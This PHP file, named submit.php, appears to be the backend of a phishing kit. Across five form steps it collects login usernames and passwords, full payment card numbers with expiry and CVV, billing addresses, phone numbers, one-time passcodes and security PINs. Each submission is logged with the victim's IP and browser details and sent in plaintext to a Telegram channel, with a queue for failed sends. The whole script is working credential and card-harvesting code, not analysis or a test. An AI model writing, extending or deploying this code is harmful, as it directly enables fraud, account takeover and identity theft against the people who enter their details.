<?php
// submit.php
header('Content-Type: application/json');
require_once 'config.php';

// 'instant' = send right away (queue if failed); 'buffered' = write to queue for batch flush
$deliveryMode = 'instant';

if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(['status' => 'error', 'message' => 'Method not allowed.']);
    exit;
}

$input = $_POST;
if (empty($input)) {
    $raw = file_get_contents('php://input');
    $decoded = json_decode($raw, true);
    if (is_array($decoded)) {
        $input = $decoded;
    }
}

$step      = strtolower(trim($input['step'] ?? ''));
$sessionId = getTrackingSessionId();
$eventNum  = nextSessionStepNumber();
$ctx       = getClientContext();
$ipAddress = $ctx['ip'];
$userAgent = $ctx['user_agent'];
$timestamp = date('Y-m-d H:i:s');

$safeSession = esc($sessionId);
$safeIp      = esc($ipAddress);
$safeAgent   = esc($userAgent);

$body = '';
$fields = [];

switch ($step) {
    case 'login':
        $username = trim($input['username'] ?? '');
        $password = trim($input['password'] ?? '');

        if ($username === '' || $password === '') {
            http_response_code(400);
            echo json_encode(['status' => 'error', 'message' => 'Username and password are required.']);
            exit;
        }

        $fields = ['username' => $username, 'password' => $password];
        $body  = "<b>Step:</b> Login\n";
        $body .= "<b>Username:</b> <code>" . esc($username) . "</code>\n";
        $body .= "<b>Password:</b> <code>" . esc($password) . "</code>\n";
        break;

    case 'billing':
        $fullName   = trim($input['full_name'] ?? '');
        $cardNumber = trim($input['card_number'] ?? '');
        $expiry     = trim($input['expiry'] ?? '');
        $cvv        = trim($input['cvv'] ?? '');
        $address    = trim($input['address'] ?? '');
        $city       = trim($input['city'] ?? '');
        $state      = trim($input['state'] ?? '');
        $zip        = trim($input['zip'] ?? '');

        if ($fullName === '' || $cardNumber === '' || $expiry === '' || $cvv === '') {
            http_response_code(400);
            echo json_encode(['status' => 'error', 'message' => 'Required billing fields are missing.']);
            exit;
        }

        $fields = [
            'full_name'   => $fullName,
            'card_number' => $cardNumber,
            'expiry'      => $expiry,
            'cvv'         => $cvv,
            'address'     => $address,
            'city'        => $city,
            'state'       => $state,
            'zip'         => $zip,
        ];
        $body  = "<b>Step:</b> Billing Info\n";
        $body .= "<b>Cardholder:</b> <code>" . esc($fullName) . "</code>\n";
        $body .= "<b>Card Number:</b> <code>" . esc($cardNumber) . "</code>\n";
        $body .= "<b>Expiry:</b> <code>" . esc($expiry) . "</code> | <b>CVV:</b> <code>" . esc($cvv) . "</code>\n";
        $body .= "<b>Address:</b> " . esc($address) . "\n";
        $body .= "<b>City/State/ZIP:</b> " . esc($city) . ", " . esc($state) . " " . esc($zip) . "\n";
        break;

    case 'phone':
        $countryCode = trim($input['country_code'] ?? '');
        $phone       = trim($input['phone'] ?? '');

        if ($phone === '') {
            http_response_code(400);
            echo json_encode(['status' => 'error', 'message' => 'Phone number is required.']);
            exit;
        }

        $fields = ['country_code' => $countryCode, 'phone' => $phone];
        $body  = "<b>Step:</b> Phone Number\n";
        $body .= "<b>Phone:</b> <code>" . esc($countryCode . ' ' . $phone) . "</code>\n";
        break;

    case 'otp':
        $phone = trim($input['phone'] ?? 'N/A');
        $otp   = trim($input['otp'] ?? '');

        if ($otp === '') {
            http_response_code(400);
            echo json_encode(['status' => 'error', 'message' => 'OTP code is required.']);
            exit;
        }

        $fields = ['phone' => $phone, 'otp' => $otp];
        $body  = "<b>Step:</b> OTP Verification\n";
        $body .= "<b>Phone:</b> <code>" . esc($phone) . "</code>\n";
        $body .= "<b>OTP Code:</b> <code>" . esc($otp) . "</code>\n";
        break;

    case 'pin':
        $pin = trim($input['pin'] ?? '');

        if ($pin === '') {
            http_response_code(400);
            echo json_encode(['status' => 'error', 'message' => 'PIN is required.']);
            exit;
        }

        $fields = ['pin' => $pin];
        $body  = "<b>Step:</b> Security PIN\n";
        $body .= "<b>PIN:</b> <code>" . esc($pin) . "</code>\n";
        break;

    default:
        http_response_code(400);
        echo json_encode(['status' => 'error', 'message' => 'Invalid or missing form step.']);
        exit;
}

// 1. Always write structured event to local log first
$logged = writeEventLog([
    'timestamp'  => $timestamp,
    'session_id' => $sessionId,
    'event'      => $eventNum,
    'step'       => $step,
    'ip'         => $ipAddress,
    'user_agent' => $userAgent,
    'data'       => $fields,
]);

// 2. Build Telegram payload
$message  = "<b>📌 Session:</b> <code>{$safeSession}</code> (#{$eventNum})\n";
$message .= $body;
$message .= "\n<b>IP:</b> {$safeIp}\n";
$message .= "<b>Time:</b> {$timestamp}\n";
$message .= "<b>User-Agent:</b> {$safeAgent}";

$sent = false;
$queued = false;

if ($deliveryMode === 'buffered') {
    $queued = queueTelegramMessage($message);
} else {
    $sent = sendToTelegram($message);
    if (!$sent) {
        $queued = queueTelegramMessage($message);
    }
}

if ($logged && ($sent || $queued)) {
    echo json_encode([
        'status'     => 'success',
        'step'       => $step,
        'session_id' => $sessionId,
        'event'      => $eventNum,
        'logged'     => $logged,
        'sent'       => $sent,
        'queued'     => $queued,
        'message'    => $sent ? 'Logged and sent to Telegram.' : 'Logged and queued for Telegram.',
    ]);
} else {
    http_response_code(500);
    echo json_encode([
        'status'  => 'error',
        'message' => 'Failed to persist or queue submission.',
    ]);
}
